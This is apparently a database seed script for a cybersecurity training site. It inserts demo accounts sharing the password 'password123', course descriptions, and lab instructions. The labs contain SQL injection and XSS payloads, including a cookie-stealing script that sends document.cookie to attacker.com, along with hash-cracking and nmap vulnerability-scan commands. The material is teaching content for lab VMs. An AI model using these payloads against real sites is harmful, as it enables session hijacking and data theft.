import "dotenv/config";
import { Pool } from "pg";
import { drizzle } from "drizzle-orm/node-postgres";
import * as schema from "./schema";
import bcrypt from "bcryptjs";

async function seed() {
  const pool = new Pool({
    connectionString:
      process.env.DATABASE_URL ||
      "postgresql://postgres:postgres@127.0.0.1:5432/app_db",
  });
  const db = drizzle(pool);

  console.log("🌱 Seeding database...");

  // Clear existing data
  await db.delete(schema.userAchievements);
  await db.delete(schema.achievements);
  await db.delete(schema.notes);
  await db.delete(schema.bookmarks);
  await db.delete(schema.labSubmissions);
  await db.delete(schema.userProgress);
  await db.delete(schema.labs);
  await db.delete(schema.lessons);
  await db.delete(schema.modules);
  await db.delete(schema.courses);
  await db.delete(schema.users);

  // Create users
  const passwordHash = await bcrypt.hash("password123", 12);

  const [demoUser] = await db
    .insert(schema.users)
    .values([
      {
        email: "demo@cyberguard.io",
        name: "Alex Rivera",
        passwordHash,
        bio: "Aspiring cybersecurity analyst. Learning something new every day!",
        xp: 2750,
        level: 6,
        streak: 12,
        role: "student",
      },
      {
        email: "admin@cyberguard.io",
        name: "Sarah Chen",
        passwordHash,
        bio: "Senior Security Engineer & CyberGuard Lead Instructor",
        xp: 15000,
        level: 30,
        streak: 45,
        role: "admin",
      },
      {
        email: "jane@example.com",
        name: "Jane Morgan",
        passwordHash,
        bio: "IT student transitioning to cybersecurity",
        xp: 1200,
        level: 3,
        streak: 5,
        role: "student",
      },
    ])
    .returning();

  // Create courses
  const coursesData = [
    {
      title: "Cybersecurity Fundamentals",
      slug: "cybersecurity-fundamentals",
      description:
        "Master the core concepts of cybersecurity — CIA triad, threat landscapes, risk management, and security frameworks. Build a solid foundation through hands-on exercises.",
      longDescription:
        "This foundational course covers everything you need to know to start your cybersecurity journey. From understanding the CIA triad (Confidentiality, Integrity, Availability) to exploring modern threat landscapes, you will build practical skills through guided labs and real-world scenarios. By the end, you will have completed projects including security assessments, risk analysis reports, and incident documentation.",
      icon: "Shield",
      difficulty: "beginner" as const,
      category: "Foundations",
      estimatedHours: 12,
      labPercentage: 80,
      prerequisites: "Basic computer literacy",
      order: 1,
    },
    {
      title: "Linux for Hackers",
      slug: "linux-for-hackers",
      description:
        "Learn the Linux operating system from a security perspective. Master the command line, file permissions, networking tools, and scripting for penetration testing.",
      longDescription:
        "Linux is the backbone of cybersecurity. In this project-based course, you will learn to navigate the Linux file system, manage permissions, use networking tools like netcat and nmap, write Bash scripts for automation, and set up your own hacking lab environment. 80% of this course is hands-on lab work.",
      icon: "Terminal",
      difficulty: "beginner" as const,
      category: "Operating Systems",
      estimatedHours: 16,
      labPercentage: 85,
      prerequisites: "None",
      order: 2,
    },
    {
      title: "Network Security & Analysis",
      slug: "network-security-analysis",
      description:
        "Understand network protocols, capture and analyze traffic with Wireshark, configure firewalls, and detect intrusions in hands-on network security labs.",
      longDescription:
        "Networks are where attacks happen. This course teaches you TCP/IP fundamentals, packet analysis with Wireshark, firewall configuration, IDS/IPS systems, and network monitoring. Through project-based labs, you will analyze real packet captures, configure network defenses, and detect malicious traffic patterns.",
      icon: "Network",
      difficulty: "beginner" as const,
      category: "Networking",
      estimatedHours: 14,
      labPercentage: 80,
      prerequisites: "Basic networking knowledge",
      order: 3,
    },
    {
      title: "Web Application Security",
      slug: "web-application-security",
      description:
        "Learn to find and exploit common web vulnerabilities including XSS, SQL Injection, CSRF, and authentication flaws using OWASP methodology.",
      longDescription:
        "Web applications are the most common attack surface. Learn the OWASP Top 10 vulnerabilities hands-on: SQL Injection, Cross-Site Scripting (XSS), Cross-Site Request Forgery (CSRF), broken authentication, and more. You will use tools like Burp Suite and OWASP ZAP while practicing on intentionally vulnerable applications.",
      icon: "Globe",
      difficulty: "intermediate" as const,
      category: "Application Security",
      estimatedHours: 20,
      labPercentage: 85,
      prerequisites: "Cybersecurity Fundamentals, basic web development",
      order: 4,
    },
    {
      title: "Ethical Hacking & Penetration Testing",
      slug: "ethical-hacking-pentesting",
      description:
        "Conduct authorized security assessments using industry-standard tools. Learn reconnaissance, scanning, exploitation, and professional reporting.",
      longDescription:
        "Become an ethical hacker. This comprehensive course covers the full penetration testing methodology: reconnaissance, scanning, enumeration, exploitation, post-exploitation, and reporting. Use tools like Nmap, Metasploit, Burp Suite, and custom scripts in realistic lab environments.",
      icon: "Crosshair",
      difficulty: "intermediate" as const,
      category: "Offensive Security",
      estimatedHours: 24,
      labPercentage: 90,
      prerequisites: "Linux for Hackers, Network Security",
      order: 5,
    },
    {
      title: "Cryptography Essentials",
      slug: "cryptography-essentials",
      description:
        "Understand encryption, hashing, digital signatures, PKI, and implement cryptographic solutions in real-world scenarios.",
      longDescription:
        "Cryptography is the foundation of digital security. Learn symmetric and asymmetric encryption, hashing algorithms, digital signatures, certificate management, and PKI infrastructure. Hands-on labs include implementing encryption schemes, cracking weak ciphers, and setting up TLS/SSL.",
      icon: "Lock",
      difficulty: "intermediate" as const,
      category: "Cryptography",
      estimatedHours: 10,
      labPercentage: 75,
      prerequisites: "Cybersecurity Fundamentals",
      order: 6,
    },
    {
      title: "Security Operations & Incident Response",
      slug: "security-operations-ir",
      description:
        "Learn to monitor systems with SIEM tools, investigate security incidents, perform digital forensics, and create incident response procedures.",
      longDescription:
        "Prepare for a career in security operations. This course covers SIEM tools (Splunk, ELK Stack), log analysis, threat hunting, incident response procedures, and basic digital forensics. Through realistic scenarios, you will investigate simulated breaches and document your findings.",
      icon: "Eye",
      difficulty: "intermediate" as const,
      category: "Blue Team",
      estimatedHours: 18,
      labPercentage: 80,
      prerequisites: "Network Security, Cybersecurity Fundamentals",
      order: 7,
    },
    {
      title: "Python for Cybersecurity",
      slug: "python-for-cybersecurity",
      description:
        "Write Python scripts for security automation, vulnerability scanning, packet manipulation, and forensic analysis.",
      longDescription:
        "Python is the most popular language in cybersecurity. Learn to write scripts for port scanning, packet sniffing, password cracking, web scraping, malware analysis, and security automation. Each module includes a project where you build a real security tool.",
      icon: "Code",
      difficulty: "beginner" as const,
      category: "Programming",
      estimatedHours: 15,
      labPercentage: 90,
      prerequisites: "Basic programming concepts",
      order: 8,
    },
  ];

  const insertedCourses = await db
    .insert(schema.courses)
    .values(coursesData)
    .returning();

  // Create modules and lessons for first course (Cybersecurity Fundamentals)
  const course1 = insertedCourses[0];
  const course1Modules = await db
    .insert(schema.modules)
    .values([
      {
        courseId: course1.id,
        title: "Introduction to Cybersecurity",
        description:
          "What is cybersecurity, why it matters, and career paths available",
        order: 1,
      },
      {
        courseId: course1.id,
        title: "The CIA Triad & Security Principles",
        description:
          "Understanding Confidentiality, Integrity, and Availability",
        order: 2,
      },
      {
        courseId: course1.id,
        title: "Threat Landscape & Attack Vectors",
        description: "Common threats, malware types, and attack methodologies",
        order: 3,
      },
      {
        courseId: course1.id,
        title: "Security Frameworks & Compliance",
        description: "NIST, ISO 27001, and regulatory compliance",
        order: 4,
      },
      {
        courseId: course1.id,
        title: "Risk Assessment Project",
        description:
          "Hands-on: Conduct a complete risk assessment of a simulated organization",
        order: 5,
      },
    ])
    .returning();

  // Lessons for Module 1
  await db.insert(schema.lessons).values([
    {
      moduleId: course1Modules[0].id,
      title: "What is Cybersecurity?",
      content: `# What is Cybersecurity?

Cybersecurity is the practice of protecting systems, networks, programs, and data from digital attacks, unauthorized access, and damage. In today's interconnected world, cybersecurity has become one of the most critical fields in technology.

## Why Cybersecurity Matters

- **Data Breaches**: In 2023, the average cost of a data breach was $4.45 million
- **Ransomware**: Attacks occur every 11 seconds, affecting businesses of all sizes
- **Skills Gap**: There are over 3.5 million unfilled cybersecurity positions globally
- **Digital Transformation**: As more services move online, the attack surface grows exponentially

## Key Domains in Cybersecurity

1. **Network Security** — Protecting network infrastructure from intrusions
2. **Application Security** — Securing software from vulnerabilities 
3. **Cloud Security** — Protecting cloud-based assets and services
4. **Identity & Access Management** — Controlling who can access what
5. **Incident Response** — Detecting and responding to security breaches
6. **Digital Forensics** — Investigating cyber crimes and attacks

## Career Paths

- Security Analyst
- Penetration Tester / Ethical Hacker
- Security Engineer
- Incident Responder
- Security Architect
- Chief Information Security Officer (CISO)

> **Beginner Tip**: You don't need a computer science degree to start in cybersecurity. Curiosity, persistence, and hands-on practice are your greatest assets.`,
      type: "theory",
      order: 1,
      xpReward: 15,
      estimatedMinutes: 20,
    },
    {
      moduleId: course1Modules[0].id,
      title: "Setting Up Your Security Lab",
      content: `# Setting Up Your Security Lab

Every cybersecurity professional needs a safe environment to practice. In this lesson, we'll set up a virtual lab.

## What You'll Need

- **VirtualBox** or **VMware** (free) — Virtualization software
- **Kali Linux** — The penetration testing distribution
- **Metasploitable 2** — An intentionally vulnerable VM for practice

## Step-by-Step Setup

### 1. Install VirtualBox
Download from virtualbox.org and install for your operating system.

### 2. Download Kali Linux VM
Get the pre-built VM image from kali.org/get-kali/

### 3. Import and Configure
- Import the OVA file into VirtualBox
- Allocate at least 2GB RAM and 2 CPU cores
- Set network to NAT or Host-Only for safety

### 4. Verify Installation
Boot your Kali VM and open a terminal:
\`\`\`bash
# Check your IP address
ip addr show

# Update the system
sudo apt update && sudo apt upgrade -y

# Verify tools are installed
nmap --version
wireshark --version
\`\`\`

## Lab Safety Rules

⚠️ **IMPORTANT**: Never use security tools on systems you don't own or have permission to test. Always practice in isolated lab environments.

1. Keep your lab VMs on isolated networks
2. Never scan external networks without authorization
3. Document everything you do in your lab
4. Use snapshots before making changes`,
      type: "lab",
      order: 2,
      xpReward: 30,
      estimatedMinutes: 45,
    },
  ]);

  // Lessons for Module 2
  await db.insert(schema.lessons).values([
    {
      moduleId: course1Modules[1].id,
      title: "The CIA Triad Explained",
      content: `# The CIA Triad

The CIA Triad is the foundation of all cybersecurity. Every security decision you make should consider these three principles.

## Confidentiality
Ensuring that information is accessible only to those authorized to access it.

**Examples:**
- Encryption of data at rest and in transit
- Access control lists (ACLs)
- Multi-factor authentication (MFA)
- Data classification (Public, Internal, Confidential, Secret)

**Real-world breach:** In 2017, Equifax exposed 147 million people's personal data due to a failure in confidentiality controls.

## Integrity
Ensuring that data is accurate, complete, and hasn't been tampered with.

**Examples:**
- Hash functions (SHA-256, MD5)
- Digital signatures
- Version control systems
- Database constraints and validation

**Real-world example:** Software supply chain attacks (like SolarWinds) compromise integrity by injecting malicious code into trusted updates.

## Availability
Ensuring that systems and data are accessible when needed by authorized users.

**Examples:**
- Redundant systems and failover
- DDoS protection
- Backup and disaster recovery
- Load balancing

**Real-world attack:** DDoS attacks against DNS provider Dyn (2016) took down Twitter, Netflix, and Reddit for hours.

## Practice Exercise
For each scenario below, identify which CIA principle is primarily at risk:
1. A hacker changes patient records in a hospital database
2. A ransomware attack encrypts all company files
3. An employee emails customer data to their personal account`,
      type: "theory",
      order: 1,
      xpReward: 20,
      estimatedMinutes: 25,
    },
  ]);

  // Create modules for Linux course
  const course2 = insertedCourses[1];
  const course2Modules = await db
    .insert(schema.modules)
    .values([
      {
        courseId: course2.id,
        title: "Getting Started with Linux",
        description: "Installation, desktop environments, and first commands",
        order: 1,
      },
      {
        courseId: course2.id,
        title: "Command Line Mastery",
        description: "Essential commands, piping, redirection, and scripting",
        order: 2,
      },
      {
        courseId: course2.id,
        title: "File System & Permissions",
        description: "Linux file hierarchy, users, groups, and permissions",
        order: 3,
      },
      {
        courseId: course2.id,
        title: "Networking Tools",
        description: "Using netcat, nmap, curl, and network diagnostics",
        order: 4,
      },
      {
        courseId: course2.id,
        title: "Bash Scripting for Security",
        description: "Write automation scripts for security tasks",
        order: 5,
      },
    ])
    .returning();

  await db.insert(schema.lessons).values([
    {
      moduleId: course2Modules[0].id,
      title: "Why Linux for Cybersecurity?",
      content: `# Why Linux for Cybersecurity?

Linux is the operating system of choice for cybersecurity professionals. Here's why:

## Linux Powers the Internet
- Over 96% of the world's top 1 million servers run Linux
- Most network devices, IoT devices, and embedded systems run Linux
- Major cloud platforms (AWS, Google Cloud, Azure) primarily use Linux

## Security Tools are Built for Linux
- **Kali Linux**: 600+ penetration testing tools pre-installed
- **Parrot OS**: Security-focused distribution
- Most security tools are written for and tested on Linux first

## Learning Linux = Understanding Your Target
- Most servers you'll test run Linux
- Understanding Linux internals helps you find vulnerabilities
- Log analysis, forensics, and incident response require Linux skills

## Key Distributions for Security
| Distribution | Purpose |
|---|---|
| Kali Linux | Penetration testing |
| Parrot OS | Security & privacy |
| Ubuntu Server | General purpose servers |
| SIFT Workstation | Digital forensics |
| Security Onion | Network monitoring |`,
      type: "theory",
      order: 1,
      xpReward: 10,
      estimatedMinutes: 15,
    },
  ]);

  // Create labs
  const labsData = [
    {
      courseId: course1.id,
      moduleId: course1Modules[0].id,
      title: "Lab: Build Your First Security Lab Environment",
      slug: "build-security-lab",
      description:
        "Set up a complete virtual security lab with Kali Linux and vulnerable targets. This is your sandbox for all future exercises.",
      instructions: `# Build Your First Security Lab

## Objective
Set up a fully functional security testing lab using virtualization.

## Prerequisites
- Computer with at least 8GB RAM
- 50GB free disk space
- VirtualBox installed

## Steps

### Step 1: Download Required Images
1. Download Kali Linux VM from https://www.kali.org/get-kali/
2. Download Metasploitable 2 from SourceForge
3. Download DVWA (Damn Vulnerable Web Application)

### Step 2: Create an Isolated Network
1. Open VirtualBox → File → Host Network Manager
2. Create a new Host-Only network (e.g., 192.168.56.0/24)
3. Enable DHCP server on the network

### Step 3: Import Kali Linux
1. File → Import Appliance → Select Kali OVA
2. Configure: 2+ CPU cores, 4GB RAM
3. Network: Adapter 1 = NAT, Adapter 2 = Host-Only

### Step 4: Import Metasploitable 2
1. Create new VM → Linux, Ubuntu 64-bit
2. Use existing VMDK disk
3. Network: Adapter 1 = Host-Only only (isolate it!)

### Step 5: Verify Connectivity
From Kali terminal:
\`\`\`bash
# Find your IP
ip addr show eth1

# Scan the network for other hosts
nmap -sn 192.168.56.0/24

# You should see Metasploitable's IP
\`\`\`

### Step 6: Take Snapshots
Always snapshot your VMs before and after major changes.

## Verification
- [ ] Kali Linux boots and has internet access
- [ ] Metasploitable is reachable from Kali
- [ ] Metasploitable is NOT reachable from the internet
- [ ] You've taken clean snapshots of both VMs`,
      labType: "guided" as const,
      difficulty: "beginner" as const,
      xpReward: 75,
      estimatedMinutes: 60,
      hints: [
        "If VMs can't communicate, check that both are on the same Host-Only network",
        "If Kali has no internet, make sure NAT adapter is enabled",
        "Use 'ip addr show' instead of 'ifconfig' on modern Linux",
      ],
      objectives: [
        "Install and configure VirtualBox",
        "Import Kali Linux and Metasploitable VMs",
        "Create an isolated Host-Only network",
        "Verify connectivity between VMs",
        "Take clean snapshots for future labs",
      ],
      tools: ["VirtualBox", "Kali Linux", "Metasploitable 2"],
      order: 1,
    },
    {
      courseId: course1.id,
      moduleId: course1Modules[2].id,
      title: "Lab: Malware Analysis Sandbox",
      slug: "malware-analysis-sandbox",
      description:
        "Create a safe environment for analyzing malware samples. Learn static and dynamic analysis techniques without risking your host system.",
      instructions: `# Malware Analysis Sandbox Lab

## Objective
Set up a malware analysis environment and analyze a safe sample.

## ⚠️ Safety Warning
NEVER analyze real malware on your host machine. Always use isolated VMs!

## Part 1: Environment Setup
1. Create a Windows VM (evaluation copy is free from Microsoft)
2. Install analysis tools:
   - PEStudio (static analysis)
   - Process Monitor (dynamic analysis)
   - Wireshark (network analysis)
   - IDA Free (disassembler)
3. Disable network or use a monitoring proxy
4. Take a clean snapshot

## Part 2: Static Analysis
Analyze the provided safe sample without executing it:
\`\`\`
1. Check file hash (SHA256)
2. Examine PE headers with PEStudio
3. Look for suspicious strings
4. Check imported DLLs and functions
5. Note any obfuscation or packing
\`\`\`

## Part 3: Dynamic Analysis
Execute in sandbox and monitor:
\`\`\`
1. Start Process Monitor with filters
2. Start Wireshark capture
3. Run the sample
4. Document: processes created, files modified, registry changes
5. Analyze network connections attempted
\`\`\`

## Deliverable
Write a 1-page malware analysis report with your findings.`,
      labType: "guided" as const,
      difficulty: "intermediate" as const,
      xpReward: 100,
      estimatedMinutes: 90,
      hints: [
        "Always snapshot before running any sample",
        "Look for strings like URLs, IP addresses, and file paths in static analysis",
        "Process Monitor filters: exclude known system processes for cleaner results",
      ],
      objectives: [
        "Set up an isolated malware analysis VM",
        "Perform static analysis on a sample",
        "Perform dynamic analysis with monitoring tools",
        "Write a professional analysis report",
      ],
      tools: [
        "VirtualBox",
        "PEStudio",
        "Process Monitor",
        "Wireshark",
        "IDA Free",
      ],
      order: 2,
    },
    {
      courseId: insertedCourses[1].id,
      moduleId: course2Modules[1].id,
      title: "Lab: Linux Command Line Challenge",
      slug: "linux-cli-challenge",
      description:
        "Test your Linux command line skills with a series of increasingly difficult challenges. Find hidden files, manipulate text, and chain commands.",
      instructions: `# Linux Command Line Challenge

## Rules
Complete each task using only the command line. No GUI tools!

## Challenge 1: File Detective (Easy)
\`\`\`bash
# Find all files in /var/log modified in the last 24 hours
find /var/log -mtime -1 -type f

# Count the number of lines in /etc/passwd
wc -l /etc/passwd

# Find all SUID binaries on the system
find / -perm -u=s -type f 2>/dev/null
\`\`\`

## Challenge 2: Text Manipulation (Medium)
\`\`\`bash
# Extract all unique IP addresses from a log file
grep -oE '([0-9]{1,3}\\.){3}[0-9]{1,3}' /var/log/auth.log | sort -u

# Find the 10 most common words in a file
cat file.txt | tr -s ' ' '\\n' | sort | uniq -c | sort -rn | head -10

# Replace all instances of "http" with "https" in config files
sed -i 's/http:/https:/g' config.txt
\`\`\`

## Challenge 3: Process & Network (Hard)
\`\`\`bash
# Find all processes running as root
ps aux | grep ^root

# List all open network connections
ss -tuln

# Monitor a log file in real-time for "error" entries
tail -f /var/log/syslog | grep -i error
\`\`\`

## Challenge 4: Scripting (Expert)
Write a script that:
1. Scans a directory for files larger than 10MB
2. Calculates MD5 hash of each
3. Outputs results in CSV format

## Flag
Combine the first letter of each challenge answer to form the flag.`,
      labType: "challenge" as const,
      difficulty: "beginner" as const,
      xpReward: 60,
      estimatedMinutes: 45,
      hints: [
        "Use 'man' command to read documentation for any command",
        "Piping (|) connects the output of one command to the input of another",
        "grep -r searches recursively through directories",
      ],
      objectives: [
        "Navigate the Linux file system confidently",
        "Use grep, sed, awk for text processing",
        "Monitor processes and network connections",
        "Chain commands with pipes for complex operations",
      ],
      tools: ["Kali Linux Terminal", "Bash"],
      order: 1,
    },
    {
      courseId: insertedCourses[2].id,
      title: "Lab: Packet Capture & Analysis with Wireshark",
      slug: "wireshark-packet-analysis",
      description:
        "Capture live network traffic, analyze protocols, follow TCP streams, and identify suspicious activity in packet captures.",
      instructions: `# Wireshark Packet Analysis Lab

## Objective
Learn to capture, filter, and analyze network traffic using Wireshark.

## Part 1: Basic Capture
1. Open Wireshark and select your network interface
2. Start a capture
3. Generate some traffic (browse the web, ping a host)
4. Stop the capture after 2 minutes

## Part 2: Display Filters
Practice these essential filters:
\`\`\`
# Show only HTTP traffic
http

# Show DNS queries
dns

# Filter by IP address
ip.addr == 192.168.1.100

# Show only TCP SYN packets (connection attempts)
tcp.flags.syn == 1 && tcp.flags.ack == 0

# Find HTTP POST requests
http.request.method == "POST"

# Show packets with specific content
frame contains "password"
\`\`\`

## Part 3: Following Streams
1. Find an HTTP request in your capture
2. Right-click → Follow → TCP Stream
3. Observe the full request/response conversation
4. Note: Is the data encrypted or plaintext?

## Part 4: Analyze the Challenge PCAP
Download the provided PCAP file and answer:
1. How many unique IP addresses communicated?
2. What protocols were used?
3. Was any data transmitted in plaintext?
4. Can you find any credentials?
5. Is there evidence of scanning activity?

## Deliverable
Screenshot your analysis with annotated findings.`,
      labType: "guided" as const,
      difficulty: "beginner" as const,
      xpReward: 80,
      estimatedMinutes: 60,
      hints: [
        "Use Statistics → Conversations to see all communicating pairs",
        "Statistics → Protocol Hierarchy shows traffic breakdown",
        "Use 'frame contains' to search for specific strings in packets",
      ],
      objectives: [
        "Capture live network traffic",
        "Apply display filters effectively",
        "Follow and analyze TCP streams",
        "Identify suspicious patterns in packet captures",
      ],
      tools: ["Wireshark", "tcpdump", "Kali Linux"],
      order: 1,
    },
    {
      courseId: insertedCourses[3].id,
      title: "Lab: SQL Injection Attack & Defense",
      slug: "sql-injection-lab",
      description:
        "Exploit SQL injection vulnerabilities in a controlled environment, then learn to fix them. Understand both attack and defense perspectives.",
      instructions: `# SQL Injection Lab

## ⚠️ Legal Notice
Only perform these techniques on systems you own or have explicit permission to test.

## Setup
Start DVWA (Damn Vulnerable Web Application) in your lab.

## Part 1: Detection
1. Navigate to the login page
2. Try entering a single quote (') in the username field
3. Observe the error message — does it reveal database info?

## Part 2: Basic SQL Injection
\`\`\`sql
-- Try these payloads in the login field:
' OR '1'='1
' OR '1'='1' --
admin' --
' UNION SELECT 1,2,3 --
\`\`\`

## Part 3: Data Extraction
\`\`\`sql
-- Enumerate database
' UNION SELECT table_name, column_name FROM information_schema.columns --

-- Extract user data
' UNION SELECT username, password FROM users --
\`\`\`

## Part 4: Blind SQL Injection
When errors aren't displayed:
\`\`\`sql
-- Boolean-based
' AND 1=1 -- (returns normal page)
' AND 1=2 -- (returns different page)

-- Time-based
' AND SLEEP(5) -- (delays response by 5 seconds)
\`\`\`

## Part 5: Defense
Now fix the vulnerabilities:
1. Use parameterized queries / prepared statements
2. Implement input validation
3. Apply least privilege to database accounts
4. Use a Web Application Firewall (WAF)

## Python Example — Safe vs Unsafe
\`\`\`python
# ❌ VULNERABLE
query = f"SELECT * FROM users WHERE name = '{user_input}'"

# ✅ SAFE — Parameterized query
cursor.execute("SELECT * FROM users WHERE name = %s", (user_input,))
\`\`\``,
      labType: "challenge" as const,
      difficulty: "intermediate" as const,
      xpReward: 100,
      estimatedMinutes: 75,
      hints: [
        "Start with simple payloads and increase complexity",
        "Read error messages carefully — they often reveal the database type",
        "UNION attacks require matching the number of columns in the original query",
      ],
      objectives: [
        "Identify SQL injection vulnerabilities",
        "Extract data using UNION-based injection",
        "Perform blind SQL injection",
        "Implement parameterized queries as defense",
        "Configure WAF rules",
      ],
      tools: ["DVWA", "Burp Suite", "sqlmap", "Browser Developer Tools"],
      flag: "CTF{sql_1nj3ct10n_m4st3r}",
      order: 1,
    },
    {
      courseId: insertedCourses[3].id,
      title: "Lab: Cross-Site Scripting (XSS) Workshop",
      slug: "xss-workshop",
      description:
        "Find and exploit XSS vulnerabilities. Learn reflected, stored, and DOM-based XSS attacks, then implement Content Security Policy defenses.",
      instructions: `# XSS Workshop

## Types of XSS

### Reflected XSS
The malicious script is reflected off the web server in the response.

### Stored XSS
The script is permanently stored on the target server (e.g., in a database).

### DOM-based XSS
The vulnerability exists in client-side code rather than server-side.

## Exercises

### Exercise 1: Basic Reflected XSS
\`\`\`html
<!-- Try in search parameter -->
<script>alert('XSS')</script>
<img src=x onerror=alert('XSS')>
<svg onload=alert('XSS')>
\`\`\`

### Exercise 2: Filter Bypass
\`\`\`html
<!-- When <script> is filtered -->
<ScRiPt>alert('XSS')</ScRiPt>
<img src=x onerror="alert('XSS')">
<body onload="alert('XSS')">
javascript:alert('XSS')
\`\`\`

### Exercise 3: Cookie Stealing (Stored XSS)
\`\`\`html
<script>
fetch('http://attacker.com/steal?cookie='+document.cookie)
</script>
\`\`\`

## Defense
1. HTML entity encoding for output
2. Content Security Policy (CSP) headers
3. HttpOnly cookie flag
4. Input validation and sanitization`,
      labType: "challenge" as const,
      difficulty: "intermediate" as const,
      xpReward: 90,
      estimatedMinutes: 60,
      hints: [
        "Check the page source to see if your input is reflected",
        "Try different encoding (URL, HTML entities) to bypass filters",
        "Look at where your input appears — HTML context, attribute, JavaScript?",
      ],
      objectives: [
        "Identify reflected, stored, and DOM-based XSS",
        "Bypass common XSS filters",
        "Understand the impact of XSS attacks",
        "Implement CSP and output encoding defenses",
      ],
      tools: ["DVWA", "Burp Suite", "Browser Developer Tools"],
      flag: "CTF{xss_hunt3r_pr0}",
      order: 2,
    },
    {
      courseId: insertedCourses[4].id,
      title: "Lab: Network Reconnaissance with Nmap",
      slug: "nmap-recon-lab",
      description:
        "Master network scanning techniques with Nmap. Discover hosts, enumerate services, detect operating systems, and identify vulnerabilities.",
      instructions: `# Nmap Reconnaissance Lab

## Target: Your Metasploitable VM (ONLY scan targets you own!)

## Part 1: Host Discovery
\`\`\`bash
# Ping scan — find live hosts
nmap -sn 192.168.56.0/24

# ARP scan (more reliable on local networks)
nmap -PR 192.168.56.0/24
\`\`\`

## Part 2: Port Scanning
\`\`\`bash
# Quick scan of common ports
nmap 192.168.56.101

# Scan all 65535 ports
nmap -p- 192.168.56.101

# Scan specific ports
nmap -p 80,443,22,21 192.168.56.101

# UDP scan
nmap -sU --top-ports 100 192.168.56.101
\`\`\`

## Part 3: Service Detection
\`\`\`bash
# Version detection
nmap -sV 192.168.56.101

# Aggressive scan (OS + version + scripts + traceroute)
nmap -A 192.168.56.101

# Use default scripts
nmap -sC 192.168.56.101
\`\`\`

## Part 4: NSE Scripts
\`\`\`bash
# Vulnerability scanning
nmap --script vuln 192.168.56.101

# HTTP enumeration
nmap --script http-enum 192.168.56.101

# SMB enumeration
nmap --script smb-enum-shares 192.168.56.101
\`\`\`

## Part 5: Scan Report
Generate and analyze a professional scan report:
\`\`\`bash
nmap -sV -sC -oA scan_report 192.168.56.101
\`\`\`

## Deliverable
Submit a professional reconnaissance report listing all discovered services, versions, and potential vulnerabilities.`,
      labType: "guided" as const,
      difficulty: "intermediate" as const,
      xpReward: 85,
      estimatedMinutes: 60,
      hints: [
        "Start with quick scans and progressively increase detail",
        "UDP scans are slow — limit to top ports initially",
        "Save results with -oA for later analysis",
      ],
      objectives: [
        "Perform host discovery scans",
        "Use various port scanning techniques",
        "Detect services and versions",
        "Use NSE scripts for enumeration",
        "Generate professional scan reports",
      ],
      tools: ["Nmap", "Kali Linux"],
      order: 1,
    },
    {
      courseId: insertedCourses[7].id,
      title: "Lab: Build a Port Scanner in Python",
      slug: "python-port-scanner",
      description:
        "Write a multi-threaded port scanner from scratch in Python. Learn socket programming, threading, and network fundamentals.",
      instructions: `# Build a Port Scanner in Python

## Objective
Create a functional port scanner that rivals basic Nmap functionality.

## Step 1: Basic Scanner
\`\`\`python
import socket

def scan_port(target, port):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(1)
        result = sock.connect_ex((target, port))
        sock.close()
        return result == 0
    except:
        return False

# Scan common ports
target = "192.168.56.101"
for port in range(1, 1025):
    if scan_port(target, port):
        print(f"Port {port}: OPEN")
\`\`\`

## Step 2: Add Threading
\`\`\`python
import threading
from queue import Queue

def threaded_scan(target, port, results):
    if scan_port(target, port):
        results.append(port)

threads = []
results = []
for port in range(1, 65536):
    t = threading.Thread(target=threaded_scan, args=(target, port, results))
    threads.append(t)
    t.start()
    if len(threads) >= 100:  # Limit concurrent threads
        for t in threads:
            t.join()
        threads = []
\`\`\`

## Step 3: Add Banner Grabbing
\`\`\`python
def grab_banner(target, port):
    try:
        sock = socket.socket()
        sock.settimeout(2)
        sock.connect((target, port))
        banner = sock.recv(1024).decode().strip()
        sock.close()
        return banner
    except:
        return None
\`\`\`

## Step 4: Command Line Interface
Add argparse for target, port range, and thread count arguments.

## Step 5: Output Formatting
Format results like Nmap with service names and banners.

## Challenge Extension
Add OS detection using TCP/IP fingerprinting techniques.`,
      labType: "guided" as const,
      difficulty: "beginner" as const,
      xpReward: 70,
      estimatedMinutes: 90,
      hints: [
        "socket.connect_ex returns 0 on success, unlike connect which raises",
        "Use a thread pool or Queue for better thread management",
        "Common ports: 21(FTP), 22(SSH), 80(HTTP), 443(HTTPS), 3306(MySQL)",
      ],
      objectives: [
        "Understand TCP socket programming",
        "Implement multi-threaded scanning",
        "Add banner grabbing capabilities",
        "Create a professional CLI interface",
      ],
      tools: ["Python 3", "VS Code", "Kali Linux"],
      order: 1,
    },
    {
      courseId: insertedCourses[5].id,
      title: "Lab: Encryption & Hashing Workshop",
      slug: "encryption-hashing-workshop",
      description:
        "Implement encryption algorithms, crack weak hashes, and understand the difference between symmetric and asymmetric cryptography hands-on.",
      instructions: `# Encryption & Hashing Workshop

## Part 1: Hashing
\`\`\`bash
# Generate hashes
echo -n "password123" | md5sum
echo -n "password123" | sha256sum

# Crack hashes with John the Ripper
echo "5f4dcc3b5aa765d61d8327deb882cf99" > hash.txt
john --format=raw-md5 hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
\`\`\`

## Part 2: Symmetric Encryption (AES)
\`\`\`bash
# Encrypt a file with AES-256
openssl enc -aes-256-cbc -salt -in secret.txt -out encrypted.bin

# Decrypt
openssl enc -aes-256-cbc -d -in encrypted.bin -out decrypted.txt
\`\`\`

## Part 3: Asymmetric Encryption (RSA)
\`\`\`bash
# Generate RSA key pair
openssl genrsa -out private.pem 2048
openssl rsa -in private.pem -pubout -out public.pem

# Encrypt with public key
openssl rsautl -encrypt -pubin -inkey public.pem -in secret.txt -out encrypted.bin

# Decrypt with private key
openssl rsautl -decrypt -inkey private.pem -in encrypted.bin
\`\`\`

## Part 4: Digital Signatures
\`\`\`bash
# Sign a file
openssl dgst -sha256 -sign private.pem -out signature.bin document.txt

# Verify signature
openssl dgst -sha256 -verify public.pem -signature signature.bin document.txt
\`\`\`

## Challenge
Crack the following hash: \`e99a18c428cb38d5f260853678922e03\`
Hint: It's a common password!`,
      labType: "challenge" as const,
      difficulty: "intermediate" as const,
      xpReward: 75,
      estimatedMinutes: 50,
      hints: [
        "MD5 is fast to compute = fast to crack. Use stronger algorithms!",
        "rockyou.txt is a common wordlist with millions of leaked passwords",
        "AES-256 is considered secure — the key is what matters",
      ],
      objectives: [
        "Generate and compare hash values",
        "Crack weak password hashes",
        "Encrypt/decrypt with symmetric and asymmetric algorithms",
        "Create and verify digital signatures",
      ],
      tools: ["OpenSSL", "John the Ripper", "Hashcat"],
      flag: "CTF{cr4ck_th3_h4sh}",
      order: 1,
    },
    {
